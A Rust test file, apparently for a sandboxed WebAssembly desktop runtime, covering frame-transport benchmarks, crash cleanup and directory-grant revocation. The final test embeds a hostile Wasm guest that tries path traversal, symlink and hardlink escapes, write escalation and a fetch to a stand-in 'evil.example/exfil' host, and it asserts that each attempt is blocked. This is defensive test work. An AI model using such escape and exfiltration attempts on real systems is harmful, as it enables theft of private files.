use super::*;
use wasos_worker::{FrameTransportMode, ProcessAbiManager};

fn count_abi_shm_mappings_and_fds() -> (usize, usize) {
    let maps = fs::read_to_string("/proc/self/maps").unwrap_or_default();
    let mappings = maps
        .lines()
        .filter(|l| l.contains("wasos-abi-frame"))
        .count();
    let mut fds = 0usize;
    if let Ok(entries) = fs::read_dir("/proc/self/fd") {
        for entry in entries.flatten() {
            if let Ok(target) = fs::read_link(entry.path())
                && target.to_string_lossy().contains("wasos-abi-frame")
            {
                fds += 1;
            }
        }
    }
    (mappings, fds)
}

#[test]
fn desktop_shared_frame_benchmark() {
    supervised("m32_fb03::desktop_shared_frame_benchmark", || {
        let wasm = solid_surface_wasm(80);
        let host = wasos_app::boot_desktop().unwrap();
        let origin = VerifiedOrigin::https("bench.wasos.example", None).unwrap();
        let tab = host.open_tab(origin).unwrap();
        let session = host.tab_session(tab).unwrap();
        let surface = host.create_surface(session, 1280, 720).unwrap();

        for (w, h) in [(640u32, 360u32), (1280u32, 720u32)] {
            host.resize_surface(session, surface, w, h).unwrap();
            for (label, mode) in [
                ("InlinePipe", FrameTransportMode::InlinePipe),
                ("SharedMemfd", FrameTransportMode::SharedMemfd),
            ] {
                let mut mgr =
                    ProcessAbiManager::new(env!("CARGO_BIN_EXE_wasos-app"), ["--abi-child"])
                        .with_transport_mode(mode);
                let id = mgr.spawn(session, &wasm, w, h).unwrap();
                for i in 0..3u64 {
                    let _ = mgr.step_frame(session, id, 16, i * 16, vec![]).unwrap();
                }
                let before = mgr.transport_stats();
                let mut ipc_us = Vec::with_capacity(20);
                let mut upload_us = Vec::with_capacity(20);
                for i in 0..20u64 {
                    let t0 = Instant::now();
                    let rep = mgr
                        .step_frame(session, id, 16, (i + 3) * 16, vec![])
                        .unwrap();
                    ipc_us.push(t0.elapsed().as_micros());
                    let (pw, ph, rgba) = rep.presented.unwrap();
                    let t1 = Instant::now();
                    let _ = host
                        .present_surface_rgba(session, surface, pw, ph, &rgba)
                        .unwrap();
                    upload_us.push(t1.elapsed().as_micros());
                }
                let after = mgr.transport_stats();
                let inline_delta = after.inline_rgba_bytes - before.inline_rgba_bytes;
                let shared_delta = after.shared_rgba_bytes - before.shared_rgba_bytes;
                if mode == FrameTransportMode::SharedMemfd {
                    assert_eq!(inline_delta, 0);
                    assert_eq!(shared_delta, 20u64 * w as u64 * h as u64 * 4);
                }
                eprintln!(
                    "FB03 bench {label} {w}x{h}: ipc_p50={}us ipc_p95={}us upload_p50={}us inline_B={inline_delta} shared_B={shared_delta}",
                    percentile_us(&mut ipc_us, 50),
                    percentile_us(&mut ipc_us, 95),
                    percentile_us(&mut upload_us, 50),
                );
                mgr.destroy(session, id).unwrap();
            }
        }

        // Redimensionado dinámico con SharedMemfd (incremento de generación).
        let mut mgr = ProcessAbiManager::new(env!("CARGO_BIN_EXE_wasos-app"), ["--abi-child"])
            .with_transport_mode(FrameTransportMode::SharedMemfd);
        let id = mgr.spawn(session, &wasm, 640, 360).unwrap();
        for (nw, nh) in [(1280u32, 720u32), (320u32, 240u32)] {
            let rep = mgr
                .step_frame(
                    session,
                    id,
                    16,
                    100,
                    vec![AbiEvent {
                        kind: AbiEventKind::Resize,
                        a: nw,
                        b: nh,
                        c: 0,
                    }],
                )
                .unwrap();
            assert_eq!(
                rep.presented.as_ref().map(|(w, h, _)| (*w, *h)),
                Some((nw, nh))
            );
        }
        mgr.destroy(session, id).unwrap();
        host.shutdown();
        assert!(live_children().is_empty());
    });
}

#[test]
fn desktop_shared_frame_crash_attack() {
    supervised("m32_fb03::desktop_shared_frame_crash_attack", || {
        let (base_maps, base_fds) = count_abi_shm_mappings_and_fds();
        let host = wasos_app::boot_desktop().unwrap();
        assert!(host.provider_ids().contains(&20));
        let origin = VerifiedOrigin::https("crash-shm.wasos.example", None).unwrap();

        let tab_a = host.open_tab(origin.clone()).unwrap();
        let s_a = host.tab_session(tab_a).unwrap();
        let surf_a = host
            .create_tab_surface(tab_a, Rect::new(0, 56, 160, 100).unwrap())
            .unwrap();
        let inst_a = host
            .spawn_abi_app(s_a, &interactive_wasm(), 160, 100)
            .unwrap();
        let pid_a = host.abi_child_pid(s_a, inst_a).unwrap().unwrap();

        let tab_b = host.open_tab(origin).unwrap();
        let s_b = host.tab_session(tab_b).unwrap();
        let surf_b = host
            .create_tab_surface(tab_b, Rect::new(0, 56, 160, 100).unwrap())
            .unwrap();
        let inst_b = host
            .spawn_abi_app(s_b, &interactive_wasm(), 160, 100)
            .unwrap();

        let (maps_both, fds_both) = count_abi_shm_mappings_and_fds();
        assert_eq!(maps_both, base_maps + 4, "esperaba 2 mapeos por pestaña");
        assert_eq!(fds_both, base_fds + 4, "esperaba 2 fds memfd por pestaña");

        // Crash abrupto en A con slot en vuelo.
        assert!(
            Command::new("kill")
                .args(["-KILL", &pid_a.to_string()])
                .status()
                .unwrap()
                .success()
        );
        let mut slot_a = Some(inst_a);
        assert_eq!(
            host.step_tab_frame_isolated(s_a, &mut slot_a, surf_a, 16, 100, &[]),
            Err(AbiError::ExecutionFailed)
        );
        wait_no_pid(pid_a);

        let (maps_one, fds_one) = count_abi_shm_mappings_and_fds();
        assert_eq!(maps_one, base_maps + 2, "no se liberaron mapeos de tab_a");
        assert_eq!(fds_one, base_fds + 2, "no se liberaron fds de tab_a");

        // Barra de chrome intacta y tab_b progresando.
        assert!(
            host.create_tab_surface(tab_b, Rect::new(0, 0, 160, 40).unwrap())
                .is_err()
        );
        assert!(
            host.step_interactive_session(s_b, inst_b, surf_b, 16, 116)
                .is_ok()
        );

        host.close_tab(tab_a).unwrap();
        host.close_tab(tab_b).unwrap();
        host.shutdown();

        let (maps_end, fds_end) = count_abi_shm_mappings_and_fds();
        assert_eq!(maps_end, base_maps);
        assert_eq!(fds_end, base_fds);
        assert!(live_children().is_empty());
    });
}

#[test]
fn abi_process_dir_pick_list_and_cleanup_on_crash() {
    let dir = std::env::temp_dir().join(format!("wasos-abi-proc-dir-ok-{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&dir);
    std::fs::create_dir_all(dir.join("sub")).unwrap();
    std::fs::write(dir.join("sub/pista.txt"), b"audio123").unwrap();

    let wasm = wat::parse_str(
            r#"
            (module
              (import "wasos_v1" "input_poll" (func $input_poll (param i32) (result i32)))
              (import "wasos_v1" "io_submit" (func $io_submit (param i32 i32) (result i32)))
              (import "wasos_v1" "io_poll" (func $io_poll (param i32 i32) (result i32)))
              (import "wasos_v1" "log" (func $log (param i32 i32) (result i32)))
              (memory (export "memory") 2)
              (data (i32.const 0) "sub/pista.txt")
              (data (i32.const 64) "00")
              (global $next_req (mut i64) (i64.const 1))
              (func $dir_open (param $rights i32) (result i64)
                (local $req i64)
                (local.set $req (global.get $next_req))
                (global.set $next_req (i64.add (local.get $req) (i64.const 1)))
                (memory.fill (i32.const 8192) (i32.const 0) (i32.const 64))
                (i64.store (i32.const 8192) (local.get $req))
                (i32.store16 (i32.const 8200) (i32.const 2))
                (i64.store (i32.const 8224) (i64.extend_i32_u (local.get $rights)))
                (if (i32.lt_s (call $io_submit (i32.const 8192) (i32.const 1)) (i32.const 0)) (then (return (i64.const -1))))
                (if (i32.le_s (call $io_poll (i32.const 8320) (i32.const 1)) (i32.const 0)) (then (return (i64.const -5))))
                (if (i32.ne (i32.load (i32.const 8328)) (i32.const 0)) (then (return (i64.extend_i32_s (i32.load (i32.const 8328))))))
                (i64.load (i32.const 8336))
              )
              (func $dir_list (param $dh i64) (param $sub_ptr i32) (param $sub_len i32) (param $out_ptr i32) (param $out_cap i32) (result i32)
                (local $req i64)
                (local.set $req (global.get $next_req))
                (global.set $next_req (i64.add (local.get $req) (i64.const 1)))
                (memory.fill (i32.const 8192) (i32.const 0) (i32.const 64))
                (i64.store (i32.const 8192) (local.get $req))
                (i32.store16 (i32.const 8200) (i32.const 5))
                (i64.store (i32.const 8208) (local.get $dh))
                (i32.store (i32.const 8240) (local.get $sub_ptr))
                (i32.store (i32.const 8244) (local.get $sub_len))
                (i32.store (i32.const 8248) (local.get $out_ptr))
                (i32.store (i32.const 8252) (local.get $out_cap))
                (if (i32.lt_s (call $io_submit (i32.const 8192) (i32.const 1)) (i32.const 0)) (then (return (i32.const -1))))
                (if (i32.le_s (call $io_poll (i32.const 8320) (i32.const 1)) (i32.const 0)) (then (return (i32.const -5))))
                (if (i32.ne (i32.load (i32.const 8328)) (i32.const 0)) (then (return (i32.load (i32.const 8328)))))
                (i32.wrap_i64 (i64.load (i32.const 8336)))
              )
              (func $dir_open_file (param $dh i64) (param $path_ptr i32) (param $path_len i32) (param $rights i32) (result i64)
                (local $req i64)
                (local.set $req (global.get $next_req))
                (global.set $next_req (i64.add (local.get $req) (i64.const 1)))
                (memory.fill (i32.const 8192) (i32.const 0) (i32.const 64))
                (i64.store (i32.const 8192) (local.get $req))
                (i32.store16 (i32.const 8200) (i32.const 6))
                (i64.store (i32.const 8208) (local.get $dh))
                (i64.store (i32.const 8224) (i64.extend_i32_u (local.get $rights)))
                (i32.store (i32.const 8240) (local.get $path_ptr))
                (i32.store (i32.const 8244) (local.get $path_len))
                (if (i32.lt_s (call $io_submit (i32.const 8192) (i32.const 1)) (i32.const 0)) (then (return (i64.const -1))))
                (if (i32.le_s (call $io_poll (i32.const 8320) (i32.const 1)) (i32.const 0)) (then (return (i64.const -5))))
                (if (i32.ne (i32.load (i32.const 8328)) (i32.const 0)) (then (return (i64.extend_i32_s (i32.load (i32.const 8328))))))
                (i64.load (i32.const 8336))
              )
              (func $fs_read (param $fh i64) (param $off i64) (param $out_ptr i32) (param $out_cap i32) (result i32)
                (local $req i64)
                (local.set $req (global.get $next_req))
                (global.set $next_req (i64.add (local.get $req) (i64.const 1)))
                (memory.fill (i32.const 8192) (i32.const 0) (i32.const 64))
                (i64.store (i32.const 8192) (local.get $req))
                (i32.store16 (i32.const 8200) (i32.const 3))
                (i64.store (i32.const 8208) (local.get $fh))
                (i64.store (i32.const 8216) (local.get $off))
                (i32.store (i32.const 8248) (local.get $out_ptr))
                (i32.store (i32.const 8252) (local.get $out_cap))
                (if (i32.lt_s (call $io_submit (i32.const 8192) (i32.const 1)) (i32.const 0)) (then (return (i32.const -1))))
                (if (i32.le_s (call $io_poll (i32.const 8320) (i32.const 1)) (i32.const 0)) (then (return (i32.const -5))))
                (if (i32.ne (i32.load (i32.const 8328)) (i32.const 0)) (then (return (i32.load (i32.const 8328)))))
                (i32.wrap_i64 (i64.load (i32.const 8336)))
              )
              (func $log_d (param $v i32)
                (i32.store8 (i32.const 64) (i32.add (i32.const 48) (i32.div_u (local.get $v) (i32.const 10))))
                (i32.store8 (i32.const 65) (i32.add (i32.const 48) (i32.rem_u (local.get $v) (i32.const 10))))
                (drop (call $log (i32.const 64) (i32.const 2)))
              )
              (func (export "wasos_init") (param i32 i32))
              (func (export "wasos_frame") (param $dt i32)
                (local $dh i64)
                (local $fh i64)
                (if (i32.eq (local.get $dt) (i32.const 1))
                  (then
                    (drop (call $input_poll (i32.const 192)))
                    (local.set $dh (call $dir_open (i32.const 0)))
                    (call $log_d (call $dir_list (local.get $dh) (i32.const 0) (i32.const 0) (i32.const 256) (i32.const 512)))
                    (local.set $fh (call $dir_open_file (local.get $dh) (i32.const 0) (i32.const 13) (i32.const 0)))
                    (call $log_d (call $fs_read (local.get $fh) (i64.const 0) (i32.const 1024) (i32.const 64)))
                  )
                )
                (if (i32.eq (local.get $dt) (i32.const 2))
                  (then (unreachable))
                )
              )
            )
            "#,
        )
        .unwrap();

    supervised(
        "m32_fb03::abi_process_dir_pick_list_and_cleanup_on_crash",
        || {
            let host = wasos_app::boot_desktop().unwrap();
            let origin = VerifiedOrigin::https("dirproc.example", None).unwrap();
            let tab = host.open_tab(origin.clone()).unwrap();
            host.activate_tab(tab).unwrap();
            let s1 = host.tab_session(tab).unwrap();
            let surf = host
                .create_tab_surface(tab, Rect::new(0, 56, 320, 240).unwrap())
                .unwrap();
            let loaded = host
                .load_local_wasm(s1, origin, &wasm, 320, 240, None)
                .unwrap();
            let child_pid = host.abi_child_pid(s1, loaded.instance).unwrap().unwrap();
            host.queue_picked_dir(s1, &dir, wasos_protocol::FileRights::Read)
                .unwrap();
            let _ = host.focus_session(s1).unwrap();
            let key = AbiEvent {
                kind: AbiEventKind::KeyDown,
                a: b'o' as u32,
                b: 0,
                c: 0,
            };
            let r1 = host
                .step_abi_app(s1, loaded.instance, 1, 10, vec![key])
                .unwrap();
            assert_eq!(r1.logs, vec!["19", "08"], "logs={:?}", r1.logs);
            assert_eq!(host.fs_active_dir_grants().unwrap(), 1);
            assert_eq!(host.fs_stats().unwrap().active_grants, 1);

            // El trap Wasm se comunica por IPC. El turno aislado del escritorio
            // es quien retira la instancia y revoca sus permisos al recibirlo.
            let mut slot = Some(loaded.instance);
            let r2 = host.step_tab_frame_isolated(s1, &mut slot, surf, 2, 20, &[]);
            assert_eq!(r2.unwrap_err(), AbiError::ExecutionFailed);
            assert!(slot.is_none());
            wait_no_pid(child_pid);
            assert_eq!(host.fs_active_dir_grants().unwrap(), 0);
            assert_eq!(host.fs_stats().unwrap().active_grants, 0);
            assert_eq!(
                std::fs::read(dir.join("sub/pista.txt")).unwrap(),
                b"audio123"
            );
            host.shutdown();
            assert!(live_children().is_empty());
        },
    );
    let _ = std::fs::remove_dir_all(&dir);
}

#[test]
fn abi_process_dir_escape_and_airgap_isolation_attack() {
    let dir = std::env::temp_dir().join(format!("wasos-abi-proc-dir-atk-{}", std::process::id()));
    let out = std::env::temp_dir().join(format!("wasos-abi-proc-dir-out-{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&dir);
    let _ = std::fs::remove_dir_all(&out);
    std::fs::create_dir_all(&dir).unwrap();
    std::fs::create_dir_all(&out).unwrap();
    let secret = out.join("secret.txt");
    std::fs::write(&secret, b"TOPSECRET").unwrap();
    std::fs::write(dir.join("local.txt"), b"ok-offline").unwrap();
    #[cfg(unix)]
    {
        std::os::unix::fs::symlink(&secret, dir.join("sym")).unwrap();
        std::fs::hard_link(&secret, dir.join("hlink")).unwrap();
    }

    let wasm = wat::parse_str(
            r#"
            (module
              (import "wasos_v1" "input_poll" (func $input_poll (param i32) (result i32)))
              (import "wasos_v1" "io_submit" (func $io_submit (param i32 i32) (result i32)))
              (import "wasos_v1" "io_poll" (func $io_poll (param i32 i32) (result i32)))
              (import "wasos_v1" "log" (func $log (param i32 i32) (result i32)))
              (memory (export "memory") 1)
              (data (i32.const 0) "../secret.txt")
              (data (i32.const 32) "sym")
              (data (i32.const 48) "hlink")
              (data (i32.const 64) "local.txt")
              (data (i32.const 96) "https://evil.example/exfil")
              (data (i32.const 160) "00")
              (global $next_req (mut i64) (i64.const 1))
              (func $dir_open (param $rights i32) (result i64)
                (local $req i64)
                (local.set $req (global.get $next_req))
                (global.set $next_req (i64.add (local.get $req) (i64.const 1)))
                (memory.fill (i32.const 8192) (i32.const 0) (i32.const 64))
                (i64.store (i32.const 8192) (local.get $req))
                (i32.store16 (i32.const 8200) (i32.const 2))
                (i64.store (i32.const 8224) (i64.extend_i32_u (local.get $rights)))
                (if (i32.lt_s (call $io_submit (i32.const 8192) (i32.const 1)) (i32.const 0)) (then (return (i64.const -1))))
                (if (i32.le_s (call $io_poll (i32.const 8320) (i32.const 1)) (i32.const 0)) (then (return (i64.const -5))))
                (if (i32.ne (i32.load (i32.const 8328)) (i32.const 0)) (then (return (i64.extend_i32_s (i32.load (i32.const 8328))))))
                (i64.load (i32.const 8336))
              )
              (func $dir_open_file (param $dh i64) (param $path_ptr i32) (param $path_len i32) (param $rights i32) (result i64)
                (local $req i64)
                (local.set $req (global.get $next_req))
                (global.set $next_req (i64.add (local.get $req) (i64.const 1)))
                (memory.fill (i32.const 8192) (i32.const 0) (i32.const 64))
                (i64.store (i32.const 8192) (local.get $req))
                (i32.store16 (i32.const 8200) (i32.const 6))
                (i64.store (i32.const 8208) (local.get $dh))
                (i64.store (i32.const 8224) (i64.extend_i32_u (local.get $rights)))
                (i32.store (i32.const 8240) (local.get $path_ptr))
                (i32.store (i32.const 8244) (local.get $path_len))
                (if (i32.lt_s (call $io_submit (i32.const 8192) (i32.const 1)) (i32.const 0)) (then (return (i64.const -1))))
                (if (i32.le_s (call $io_poll (i32.const 8320) (i32.const 1)) (i32.const 0)) (then (return (i64.const -5))))
                (if (i32.ne (i32.load (i32.const 8328)) (i32.const 0)) (then (return (i64.extend_i32_s (i32.load (i32.const 8328))))))
                (i64.load (i32.const 8336))
              )
              (func $fs_read (param $fh i64) (param $off i64) (param $out_ptr i32) (param $out_cap i32) (result i32)
                (local $req i64)
                (local.set $req (global.get $next_req))
                (global.set $next_req (i64.add (local.get $req) (i64.const 1)))
                (memory.fill (i32.const 8192) (i32.const 0) (i32.const 64))
                (i64.store (i32.const 8192) (local.get $req))
                (i32.store16 (i32.const 8200) (i32.const 3))
                (i64.store (i32.const 8208) (local.get $fh))
                (i64.store (i32.const 8216) (local.get $off))
                (i32.store (i32.const 8248) (local.get $out_ptr))
                (i32.store (i32.const 8252) (local.get $out_cap))
                (if (i32.lt_s (call $io_submit (i32.const 8192) (i32.const 1)) (i32.const 0)) (then (return (i32.const -1))))
                (if (i32.le_s (call $io_poll (i32.const 8320) (i32.const 1)) (i32.const 0)) (then (return (i32.const -5))))
                (if (i32.ne (i32.load (i32.const 8328)) (i32.const 0)) (then (return (i32.load (i32.const 8328)))))
                (i32.wrap_i64 (i64.load (i32.const 8336)))
              )
              (func $fetch_start (param $method i32) (param $url_ptr i32) (param $url_len i32) (param $out_ptr i32) (param $out_cap i32) (result i64)
                (local $req i64)
                (local.set $req (global.get $next_req))
                (global.set $next_req (i64.add (local.get $req) (i64.const 1)))
                (memory.fill (i32.const 8192) (i32.const 0) (i32.const 64))
                (i64.store (i32.const 8192) (local.get $req))
                (i32.store16 (i32.const 8200) (i32.const 20))
                (i64.store (i32.const 8224) (i64.extend_i32_u (local.get $method)))
                (i32.store (i32.const 8240) (local.get $url_ptr))
                (i32.store (i32.const 8244) (local.get $url_len))
                (i32.store (i32.const 8248) (local.get $out_ptr))
                (i32.store (i32.const 8252) (local.get $out_cap))
                (if (i32.lt_s (call $io_submit (i32.const 8192) (i32.const 1)) (i32.const 0)) (then (return (i64.const -1))))
                (if (i32.gt_s (call $io_poll (i32.const 8320) (i32.const 1)) (i32.const 0))
                  (then
                    (if (i32.ne (i32.load (i32.const 8328)) (i32.const 0))
                      (then (return (i64.extend_i32_s (i32.load (i32.const 8328)))))
                    )
                  )
                )
                (local.get $req)
              )
              (func $log_s (param $v i32)
                (if (i32.lt_s (local.get $v) (i32.const 0))
                  (then
                    (i32.store8 (i32.const 160) (i32.const 45))
                    (i32.store8 (i32.const 161) (i32.add (i32.const 48) (i32.sub (i32.const 0) (local.get $v))))
                    (drop (call $log (i32.const 160) (i32.const 2)))
                  )
                  (else
                    (i32.store8 (i32.const 160) (i32.add (i32.const 48) (i32.div_u (local.get $v) (i32.const 10))))
                    (i32.store8 (i32.const 161) (i32.add (i32.const 48) (i32.rem_u (local.get $v) (i32.const 10))))
                    (drop (call $log (i32.const 160) (i32.const 2)))
                  )
                )
              )
              (func (export "wasos_init") (param i32 i32))
              (func (export "wasos_frame") (param $dt i32)
                (local $dh i64)
                (local $fh i64)
                (if (i32.eq (local.get $dt) (i32.const 1))
                  (then
                    (drop (call $input_poll (i32.const 192)))
                    (local.set $dh (call $dir_open (i32.const 0)))
                    ;; traversal ../ -> -2 (PermissionDenied)
                    (call $log_s (i32.wrap_i64 (call $dir_open_file (local.get $dh) (i32.const 0) (i32.const 13) (i32.const 0))))
                    ;; symlink -> -2 (PermissionDenied)
                    (call $log_s (i32.wrap_i64 (call $dir_open_file (local.get $dh) (i32.const 32) (i32.const 3) (i32.const 0))))
                    ;; hardlink -> -2 (PermissionDenied)
                    (call $log_s (i32.wrap_i64 (call $dir_open_file (local.get $dh) (i32.const 48) (i32.const 5) (i32.const 0))))
                    ;; escalada Write sobre Read -> -2 (PermissionDenied)
                    (call $log_s (i32.wrap_i64 (call $dir_open_file (local.get $dh) (i32.const 64) (i32.const 9) (i32.const 1))))
                    ;; archivo local válido en Modo Estanco -> 10 bytes
                    (local.set $fh (call $dir_open_file (local.get $dh) (i32.const 64) (i32.const 9) (i32.const 0)))
                    (call $log_s (call $fs_read (local.get $fh) (i64.const 0) (i32.const 256) (i32.const 64)))
                    ;; intento de exfiltración por fetch en Modo Estanco -> -2 (PermissionDenied)
                    (call $log_s (i32.wrap_i64 (call $fetch_start (i32.const 1) (i32.const 96) (i32.const 26) (i32.const 256) (i32.const 64))))
                  )
                )
              )
            )
            "#,
        )
        .unwrap();

    supervised(
        "m32_fb03::abi_process_dir_escape_and_airgap_isolation_attack",
        || {
            let host = wasos_app::boot_desktop().unwrap();
            let origin = VerifiedOrigin::https("airdir.example", None).unwrap();
            let tab = host.open_tab(origin.clone()).unwrap();
            host.activate_tab(tab).unwrap();
            let s1 = host.tab_session(tab).unwrap();
            let _surf = host
                .create_tab_surface(tab, Rect::new(0, 56, 320, 240).unwrap())
                .unwrap();
            let loaded = host
                .load_local_wasm(s1, origin, &wasm, 320, 240, None)
                .unwrap();
            let child_pid = host.abi_child_pid(s1, loaded.instance).unwrap().unwrap();
            host.set_session_airgap(s1, true);
            host.queue_picked_dir(s1, &dir, wasos_protocol::FileRights::Read)
                .unwrap();
            let _ = host.focus_session(s1).unwrap();
            let key = AbiEvent {
                kind: AbiEventKind::KeyDown,
                a: b'o' as u32,
                b: 0,
                c: 0,
            };
            let r1 = host
                .step_abi_app(s1, loaded.instance, 1, 10, vec![key])
                .unwrap();
            assert_eq!(r1.logs.len(), 6, "logs={:?}", r1.logs);
            assert_eq!(r1.logs[0], "-2");
            assert_eq!(r1.logs[1], "-2");
            assert_eq!(r1.logs[2], "-2");
            assert_eq!(r1.logs[3], "-2");
            assert_eq!(r1.logs[4], "10");
            assert_eq!(
                r1.logs[5], "-2",
                "fetch debió bloquearse por política ESTANCO (-2): {:?}",
                r1.logs
            );
            assert_eq!(std::fs::read(&secret).unwrap(), b"TOPSECRET");
            assert_eq!(std::fs::read(dir.join("local.txt")).unwrap(), b"ok-offline");
            assert_eq!(host.close_tab(tab), Ok(true));
            wait_no_pid(child_pid);
            assert_eq!(host.fs_active_dir_grants().unwrap(), 0);
            assert_eq!(host.fs_stats().unwrap().active_grants, 0);
            host.shutdown();
            assert!(live_children().is_empty());
        },
    );
    let _ = std::fs::remove_dir_all(&dir);
    let _ = std::fs::remove_dir_all(&out);
}
